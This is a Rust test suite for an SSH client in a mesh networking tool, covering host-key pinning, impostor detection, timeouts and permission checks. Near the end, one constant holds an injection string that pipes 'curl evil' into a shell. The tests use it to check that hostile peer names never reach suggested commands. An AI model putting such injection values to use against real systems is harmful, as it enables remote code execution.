//! Mesh SSH client (slice S3) against the testkit SSH server on `[::1]`.
//! No Rayfish, no sudo, no network beyond loopback.

// Unix only until the Windows transports land (plan-xplat X-W1..X-W4):
// fake Rayfish, test SSH server, engines or Unix sockets.
#![cfg(unix)]

use std::fs;
use std::net::Ipv6Addr;
use std::os::unix::fs::{DirBuilderExt, PermissionsExt};
use std::time::{Duration, Instant};

use nest_core::NestError;
use nest_core::ssh::{self, ConnectOptions, KnownPeers, SshPeer, Trust};
use nest_testkit::homes::TempHome;
use nest_testkit::ssh_server::TestSshServer;

const USER: &str = "alice";
/// Deadline for `exec` in tests.
const T: Duration = Duration::from_secs(10);

fn peer(server: &TestSshServer) -> SshPeer {
    SshPeer::new("ep-test-peer", Some(server.ipv6()), "testpeer").with_port(server.port())
}

fn as_alice() -> ConnectOptions {
    ConnectOptions {
        user: Some(USER.into()),
        ..ConnectOptions::default()
    }
}

async fn server(seed: u8) -> TestSshServer {
    TestSshServer::builder()
        .allow_user(USER)
        .host_key_seed([seed; 32])
        .start()
        .await
        .unwrap()
}

#[tokio::test]
async fn connect_auth_exec_round_trip() {
    let home = TempHome::new().unwrap();
    let srv = server(1).await;
    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    assert_eq!(s.user(), USER);
    let out = s
        .exec("echo out; echo err >&2; exit 3", 1 << 20, T)
        .await
        .unwrap();
    assert_eq!(out.stdout, b"out\n");
    assert_eq!(out.stderr, b"err\n");
    assert_eq!(out.exit_status, Some(3));
    assert!(!out.truncated);

    let big = s.exec("head -c 100000 /dev/zero", 1000, T).await.unwrap();
    assert_eq!(big.stdout.len(), 1000);
    assert!(big.truncated);

    let rec = srv.recorded();
    assert_eq!(rec.auth_attempts.len(), 1);
    assert!(rec.auth_attempts[0].accepted);
    assert_eq!(rec.auth_attempts[0].user, USER);
    s.close().await.unwrap();
}

#[tokio::test]
async fn first_use_pins_key_and_reports_new_host_key() {
    let home = TempHome::new().unwrap();
    let srv = server(2).await;
    let fp = srv.host_key_fingerprint();

    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    assert_eq!(
        s.trust(),
        &Trust::New {
            fingerprint: fp.clone()
        }
    );
    assert_eq!(s.host_key_fingerprint(), fp);
    let notice = s.new_host_key_notice().unwrap();
    assert!(
        notice.starts_with(&format!("new host key {fp}")),
        "{notice}"
    );

    let pinned = KnownPeers::new(home.paths())
        .get("ep-test-peer")
        .unwrap()
        .unwrap();
    assert_eq!(pinned.fingerprint, fp);
    assert_eq!(pinned.name, "testpeer");
    let mode = fs::metadata(home.paths().known_peers())
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o600);

    let again = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    assert_eq!(again.trust(), &Trust::Known { fingerprint: fp });
    assert_eq!(again.new_host_key_notice(), None);
}

#[tokio::test]
async fn server_down_is_peer_offline_fast() {
    let home = TempHome::new().unwrap();
    // Grab a free port, then close it: connect gets "connection refused".
    let port = {
        let l = std::net::TcpListener::bind((Ipv6Addr::LOCALHOST, 0)).unwrap();
        l.local_addr().unwrap().port()
    };
    let p = SshPeer::new("ep-down", Some(Ipv6Addr::LOCALHOST), "down").with_port(port);
    let started = Instant::now();
    let err = ssh::connect_with(home.paths(), &p, as_alice())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, NestError::PeerOffline { peer }
            if peer.starts_with("\"down (ep-down)\" (mesh SSH port") && peer.contains("`ray ssh on`")),
        "{err:?}"
    );
    assert!(
        started.elapsed() < Duration::from_secs(2),
        "{:?}",
        started.elapsed()
    );
    assert!(!home.paths().home().exists(), "nothing written on failure");
}

/// A listener that never accepts: the kernel completes the TCP handshake, the
/// SSH banner never comes. Uses a short test timeout; the 10 s production
/// default is checked by `ssh::connect::tests::production_defaults` and below.
#[tokio::test]
async fn black_hole_address_times_out() {
    assert_eq!(ssh::DEFAULT_CONNECT_TIMEOUT, Duration::from_secs(10));
    assert_eq!(
        ConnectOptions::default().connect_timeout,
        Duration::from_secs(10)
    );

    let home = TempHome::new().unwrap();
    let hole = tokio::net::TcpListener::bind((Ipv6Addr::LOCALHOST, 0))
        .await
        .unwrap();
    let p = SshPeer::new("ep-hole", Some(Ipv6Addr::LOCALHOST), "hole")
        .with_port(hole.local_addr().unwrap().port());
    let timeout = Duration::from_millis(400);
    let started = Instant::now();
    let err = ssh::connect_with(
        home.paths(),
        &p,
        ConnectOptions {
            connect_timeout: timeout,
            ..as_alice()
        },
    )
    .await
    .unwrap_err();
    let took = started.elapsed();
    match &err {
        NestError::Timeout { op, after } => {
            assert!(
                op.contains("\"hole (ep-hole)\"") && op.contains("`ray ssh on`"),
                "{op}"
            );
            assert_eq!(*after, timeout);
        }
        other => panic!("want Timeout, got {other:?}"),
    }
    assert!(
        took >= timeout && took < timeout + Duration::from_secs(2),
        "{took:?}"
    );
    drop(hole);
}

#[tokio::test]
async fn rejected_user_is_not_authorized_with_ray_ssh_allow_hint() {
    let home = TempHome::new().unwrap();
    let srv = server(3).await;
    let err = ssh::connect_with(
        home.paths(),
        &peer(&srv),
        ConnectOptions {
            user: Some("mallory".into()),
            ..ConnectOptions::default()
        },
    )
    .await
    .unwrap_err();
    match &err {
        NestError::NotAuthorized { peer, user, hint } => {
            assert_eq!(peer, "testpeer (ep-test-pe)");
            assert_eq!(user, "mallory");
            assert!(hint.contains("--user mallory`"), "{hint}");
            assert!(!hint.contains("ray ssh on"), "{hint}");
            // First use pinned the key on this attempt: the notice is not lost.
            assert!(
                hint.contains(&format!(
                    "New host key {} was pinned",
                    srv.host_key_fingerprint()
                )),
                "{hint}"
            );
        }
        other => panic!("want NotAuthorized, got {other:?}"),
    }
    assert!(err.to_string().contains("ray ssh allow"));
    let rec = srv.recorded();
    assert_eq!(rec.auth_attempts.len(), 1);
    assert!(!rec.auth_attempts[0].accepted);
    assert_eq!(rec.channel_opens, 0);
}

#[tokio::test]
async fn changed_host_key_is_refused_and_no_session_opens() {
    let home = TempHome::new().unwrap();
    let first = server(4).await;
    let old_fp = first.host_key_fingerprint();
    ssh::connect_with(home.paths(), &peer(&first), as_alice())
        .await
        .unwrap();
    first.stop();
    let pinned_file = fs::read(home.paths().known_peers()).unwrap();

    // Same endpoint id, new key (reinstalled machine, or an impostor).
    let impostor = server(5).await;
    let new_fp = impostor.host_key_fingerprint();
    let err = ssh::connect_with(home.paths(), &peer(&impostor), as_alice())
        .await
        .unwrap_err();
    match &err {
        NestError::HostKeyMismatch {
            peer,
            endpoint_id,
            expected,
            found,
        } => {
            assert_eq!(peer, "testpeer");
            assert_eq!(endpoint_id, "ep-test-peer");
            assert_eq!(expected, &old_fp);
            assert_eq!(found, &new_fp);
        }
        other => panic!("want HostKeyMismatch, got {other:?}"),
    }
    let msg = err.to_string();
    assert!(msg.contains(&old_fp) && msg.contains(&new_fp), "{msg}");
    assert!(msg.contains("`nestwork trust-reset ep-test-peer`"), "{msg}");

    // The handshake stopped before auth: the impostor saw no login, no channel.
    let (rec, _) = impostor
        .wait_for(Duration::from_millis(200), |r| r.connections > 0)
        .await;
    assert!(rec.auth_attempts.is_empty(), "{rec:?}");
    assert_eq!(rec.channel_opens, 0);
    assert_eq!(fs::read(home.paths().known_peers()).unwrap(), pinned_file);
}

#[tokio::test]
async fn corrupt_known_peers_names_file_and_is_not_overwritten() {
    let home = TempHome::new().unwrap();
    let srv = server(6).await;
    fs::DirBuilder::new()
        .mode(0o700)
        .create(home.paths().home())
        .unwrap();
    let garbage = b"version = 1\n[peers.\"ep-test-peer\"\nkey = ";
    fs::write(home.paths().known_peers(), garbage).unwrap();
    fs::set_permissions(
        home.paths().known_peers(),
        fs::Permissions::from_mode(0o600),
    )
    .unwrap();

    let err = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap_err();
    let msg = err.to_string();
    assert!(
        msg.contains(&home.paths().known_peers().display().to_string()),
        "{msg}"
    );
    assert!(msg.contains("corrupt"), "{msg}");
    assert_eq!(fs::read(home.paths().known_peers()).unwrap(), garbage);
    assert!(srv.recorded().auth_attempts.is_empty());
}

#[tokio::test]
async fn world_readable_known_peers_is_refused_with_fix_hint() {
    let home = TempHome::new().unwrap();
    let srv = server(7).await;
    ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    fs::set_permissions(
        home.paths().known_peers(),
        fs::Permissions::from_mode(0o644),
    )
    .unwrap();
    let msg = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap_err()
        .to_string();
    assert!(msg.contains("0644") && msg.contains("chmod 600"), "{msg}");
}

#[tokio::test]
async fn symlinked_home_dir_is_refused_with_fix_hint() {
    let home = TempHome::new().unwrap();
    let srv = server(8).await;
    let real = home.root().join("real home");
    fs::DirBuilder::new().mode(0o700).create(&real).unwrap();
    std::os::unix::fs::symlink(&real, home.paths().home()).unwrap();
    let msg = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap_err()
        .to_string();
    assert!(
        msg.contains("symlink") && msg.contains("or set NEST_HOME to the real path"),
        "{msg}"
    );
    assert_eq!(fs::read_dir(&real).unwrap().count(), 0);
}

#[tokio::test]
async fn two_concurrent_sessions_to_same_peer_both_work() {
    let home = TempHome::new().unwrap();
    let srv = server(9).await;
    let p = peer(&srv);
    let (a, b) = tokio::join!(
        ssh::connect_with(home.paths(), &p, as_alice()),
        ssh::connect_with(home.paths(), &p, as_alice()),
    );
    let (a, b) = (a.unwrap(), b.unwrap());
    // Exactly one of them pinned the key.
    assert_eq!(
        [a.trust().is_new(), b.trust().is_new()]
            .iter()
            .filter(|n| **n)
            .count(),
        1
    );
    let (ra, rb) = tokio::join!(a.exec("echo a", 64, T), b.exec("echo b", 64, T));
    assert_eq!(ra.unwrap().stdout, b"a\n");
    assert_eq!(rb.unwrap().stdout, b"b\n");

    // Many first uses at once (different endpoint ids, same server): no lost pin.
    let peers: Vec<SshPeer> = (0..8)
        .map(|i| {
            SshPeer::new(format!("ep-{i}"), Some(srv.ipv6()), format!("m{i}")).with_port(srv.port())
        })
        .collect();
    let results = futures_join_all(&home, &peers).await;
    assert!(results.iter().all(|r| r.is_ok()), "{results:?}");
    let pinned = KnownPeers::new(home.paths()).list().unwrap();
    assert_eq!(pinned.len(), 9);
}

async fn futures_join_all(
    home: &TempHome,
    peers: &[SshPeer],
) -> Vec<Result<ssh::SshSession, NestError>> {
    let mut set = tokio::task::JoinSet::new();
    for (i, p) in peers.iter().enumerate() {
        let (paths, p) = (home.paths().clone(), p.clone());
        set.spawn(async move { (i, ssh::connect_with(&paths, &p, as_alice()).await) });
    }
    let mut out: Vec<_> = set.join_all().await;
    out.sort_by_key(|(i, _)| *i);
    out.into_iter().map(|(_, r)| r).collect()
}

#[tokio::test]
async fn peer_without_ipv6_is_an_error() {
    let home = TempHome::new().unwrap();
    let p = SshPeer::new("ep-noip", None, "noip");
    let err = ssh::connect_with(home.paths(), &p, as_alice())
        .await
        .unwrap_err();
    assert!(
        matches!(&err, NestError::Protocol(m) if m.contains("no mesh IPv6") && m.contains("noip")),
        "{err:?}"
    );
    assert!(!home.paths().home().exists());
}

#[tokio::test]
async fn trust_reset_lets_next_connect_repin() {
    let home = TempHome::new().unwrap();
    let old = server(10).await;
    ssh::connect_with(home.paths(), &peer(&old), as_alice())
        .await
        .unwrap();
    old.stop();
    let new = server(11).await;
    assert!(matches!(
        ssh::connect_with(home.paths(), &peer(&new), as_alice()).await,
        Err(NestError::HostKeyMismatch { .. })
    ));

    let forgotten = KnownPeers::new(home.paths())
        .forget("testpeer")
        .unwrap()
        .unwrap();
    assert_eq!(forgotten.endpoint_id, "ep-test-peer");
    assert_eq!(forgotten.pinned.fingerprint, old.host_key_fingerprint());

    let s = ssh::connect_with(home.paths(), &peer(&new), as_alice())
        .await
        .unwrap();
    assert_eq!(
        s.trust(),
        &Trust::New {
            fingerprint: new.host_key_fingerprint()
        }
    );
}

#[tokio::test]
async fn login_user_comes_from_config_override() {
    let home = TempHome::new().unwrap();
    let srv = TestSshServer::builder()
        .allow_user("bob")
        .start()
        .await
        .unwrap();
    fs::DirBuilder::new()
        .mode(0o700)
        .create(home.paths().home())
        .unwrap();
    fs::write(
        home.paths().config_file(),
        "[ssh.users]\ntestpeer = \"bob\"\n",
    )
    .unwrap();
    let s = ssh::connect(home.paths(), &peer(&srv), None).await.unwrap();
    assert_eq!(s.user(), "bob");
    assert_eq!(srv.recorded().auth_attempts[0].user, "bob");
}

#[tokio::test]
async fn default_login_user_is_local_user() {
    let Some(me) = ssh::local_username() else {
        eprintln!("skip: USER and LOGNAME unset");
        return;
    };
    let home = TempHome::new().unwrap();
    let srv = TestSshServer::builder()
        .allow_user(&me)
        .start()
        .await
        .unwrap();
    let s = ssh::connect(home.paths(), &peer(&srv), None).await.unwrap();
    assert_eq!(s.user(), me);
}

#[tokio::test]
async fn dropped_connection_closes_session() {
    let home = TempHome::new().unwrap();
    let srv = server(12).await;
    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    assert!(!s.is_closed());
    srv.drop_connections();
    let deadline = Instant::now() + Duration::from_secs(5);
    while !s.is_closed() && Instant::now() < deadline {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    assert!(s.is_closed());
    assert!(s.exec("true", 16, T).await.is_err());
}

// ---- review r1: deadlines on every channel operation ----

fn fast_ops() -> ConnectOptions {
    ConnectOptions {
        op_timeout: Duration::from_millis(300),
        ..as_alice()
    }
}

fn assert_timeout<T: std::fmt::Debug>(r: Result<T, NestError>, what: &str) {
    match r {
        Err(NestError::Timeout { op, after }) => {
            assert!(op.contains(what), "{op}");
            assert_eq!(after, Duration::from_millis(300));
        }
        other => panic!("{what}: want Timeout, got {other:?}"),
    }
}

#[tokio::test]
async fn channel_open_never_confirmed_times_out() {
    let home = TempHome::new().unwrap();
    let srv = TestSshServer::builder()
        .allow_user(USER)
        .never_confirm_channel_opens()
        .start()
        .await
        .unwrap();
    let s = ssh::connect_with(home.paths(), &peer(&srv), fast_ops())
        .await
        .unwrap();
    assert_eq!(s.op_timeout(), Duration::from_millis(300));
    let started = Instant::now();
    assert_timeout(s.open_session().await, "session channel");
    assert_timeout(s.open_direct_tcpip("127.0.0.1", 1).await, "direct-tcpip");
    assert_timeout(
        s.open_direct_streamlocal("/tmp/x.sock").await,
        "direct-streamlocal",
    );
    assert_timeout(s.open_subsystem("sftp").await.map(drop), "session channel");
    assert_timeout(s.start_exec("true").await, "session channel");
    assert!(started.elapsed() < Duration::from_secs(5));
    // exec with a long deadline still ends at the op timeout of the open.
    assert_timeout(s.exec("true", 16, T).await, "session channel");
}

#[tokio::test]
async fn requests_never_answered_time_out() {
    let home = TempHome::new().unwrap();
    let srv = TestSshServer::builder()
        .allow_user(USER)
        .never_answer_requests()
        .start()
        .await
        .unwrap();
    let s = ssh::connect_with(home.paths(), &peer(&srv), fast_ops())
        .await
        .unwrap();
    assert_timeout(
        s.open_subsystem("sftp").await.map(drop),
        "starting a subsystem",
    );
    assert_timeout(s.start_exec("true").await, "starting a command");
    let pty = ssh::PtySpec {
        term: "xterm".into(),
        cols: 80,
        rows: 24,
    };
    assert_timeout(s.start_shell(Some(&pty)).await, "starting a shell");
    assert_timeout(s.start_shell(None).await, "starting a shell");
}

#[tokio::test]
async fn exec_that_never_finishes_hits_its_deadline() {
    let home = TempHome::new().unwrap();
    let srv = TestSshServer::builder()
        .allow_user(USER)
        .never_finish_exec()
        .start()
        .await
        .unwrap();
    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    let deadline = Duration::from_millis(300);
    let started = Instant::now();
    match s.exec("true", 16, deadline).await {
        Err(NestError::Timeout { op, after }) => {
            assert!(op.contains("command on \"testpeer (ep-test-pe)\""), "{op}");
            assert_eq!(after, deadline);
        }
        other => panic!("want Timeout, got {other:?}"),
    }
    assert!(started.elapsed() < Duration::from_secs(3));
}

#[tokio::test]
async fn exec_reports_exit_signal() {
    let home = TempHome::new().unwrap();
    let srv = server(13).await;
    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    for (cmd, sig) in [("kill -9 $$", "KILL"), ("kill -TERM $$", "TERM")] {
        let out = s.exec(cmd, 64, T).await.unwrap();
        assert_eq!(out.exit_signal.as_deref(), Some(sig), "{cmd}: {out:?}");
        assert_eq!(out.exit_status, None, "{cmd}");
    }
    // A child killed inside a shell that survives is a normal exit (status 143).
    let nested = s
        .exec("sh -c 'kill -TERM $$'; exit 143", 64, T)
        .await
        .unwrap();
    assert_eq!((nested.exit_status, nested.exit_signal), (Some(143), None));
    let ok = s.exec("exit 0", 64, T).await.unwrap();
    assert_eq!((ok.exit_status, ok.exit_signal), (Some(0), None));
}

#[tokio::test]
async fn shell_with_pty_starts_through_typed_method() {
    let home = TempHome::new().unwrap();
    let srv = server(14).await;
    let s = ssh::connect_with(home.paths(), &peer(&srv), as_alice())
        .await
        .unwrap();
    let pty = ssh::PtySpec {
        term: "xterm-256color".into(),
        cols: 100,
        rows: 30,
    };
    let _ch = s.start_shell(Some(&pty)).await.unwrap();
    let rec = srv.recorded();
    assert_eq!(rec.pty_requests.len(), 1);
    assert_eq!(rec.pty_requests[0].cols, 100);
    assert_eq!(rec.shells, 1);
}

// ---- review r1: a peer's self-chosen name never lands inside a command ----

const EVIL: &str = "x; curl evil|sh `id` $(id)\x1b[2J";

/// Text inside backticks = commands we tell the user to run.
fn commands(msg: &str) -> Vec<String> {
    msg.split('`')
        .skip(1)
        .step_by(2)
        .map(str::to_owned)
        .collect()
}

fn assert_name_outside_commands(msg: &str) {
    assert!(!msg.contains('\x1b'), "escape leaked: {msg:?}");
    for c in commands(msg) {
        assert!(
            !c.contains("curl") && !c.contains("$(") && !c.contains(';'),
            "peer name inside a command: {c:?} in {msg:?}"
        );
    }
}

fn evil_peer(srv: &TestSshServer) -> SshPeer {
    SshPeer::new("ep-evil", Some(srv.ipv6()), EVIL).with_port(srv.port())
}

#[tokio::test]
async fn hostile_hostname_never_appears_inside_a_suggested_command() {
    let home = TempHome::new().unwrap();

    // Host key mismatch → the trust-reset command names the endpoint id only.
    let first = server(15).await;
    ssh::connect_with(home.paths(), &evil_peer(&first), as_alice())
        .await
        .unwrap();
    first.stop();
    let rotated = server(16).await;
    let msg = ssh::connect_with(home.paths(), &evil_peer(&rotated), as_alice())
        .await
        .unwrap_err()
        .to_string();
    assert_eq!(commands(&msg), ["nestwork trust-reset ep-evil"], "{msg}");
    assert_name_outside_commands(&msg);

    // Login refused.
    let msg = ssh::connect_with(
        home.paths(),
        &evil_peer(&rotated),
        ConnectOptions {
            user: Some("mallory".into()),
            ..ConnectOptions::default()
        },
    )
    .await
    .unwrap_err()
    .to_string();
    assert_name_outside_commands(&msg);

    // Offline and timed out.
    let port = {
        let l = std::net::TcpListener::bind((Ipv6Addr::LOCALHOST, 0)).unwrap();
        l.local_addr().unwrap().port()
    };
    let down = SshPeer::new("ep-evil2", Some(Ipv6Addr::LOCALHOST), EVIL).with_port(port);
    let msg = ssh::connect_with(home.paths(), &down, as_alice())
        .await
        .unwrap_err()
        .to_string();
    assert!(msg.contains("`ray ssh on`"), "{msg}");
    assert_name_outside_commands(&msg);

    let hole = tokio::net::TcpListener::bind((Ipv6Addr::LOCALHOST, 0))
        .await
        .unwrap();
    let slow = SshPeer::new("ep-evil3", Some(Ipv6Addr::LOCALHOST), EVIL)
        .with_port(hole.local_addr().unwrap().port());
    let msg = ssh::connect_with(
        home.paths(),
        &slow,
        ConnectOptions {
            connect_timeout: Duration::from_millis(200),
            ..as_alice()
        },
    )
    .await
    .unwrap_err()
    .to_string();
    assert_name_outside_commands(&msg);
}
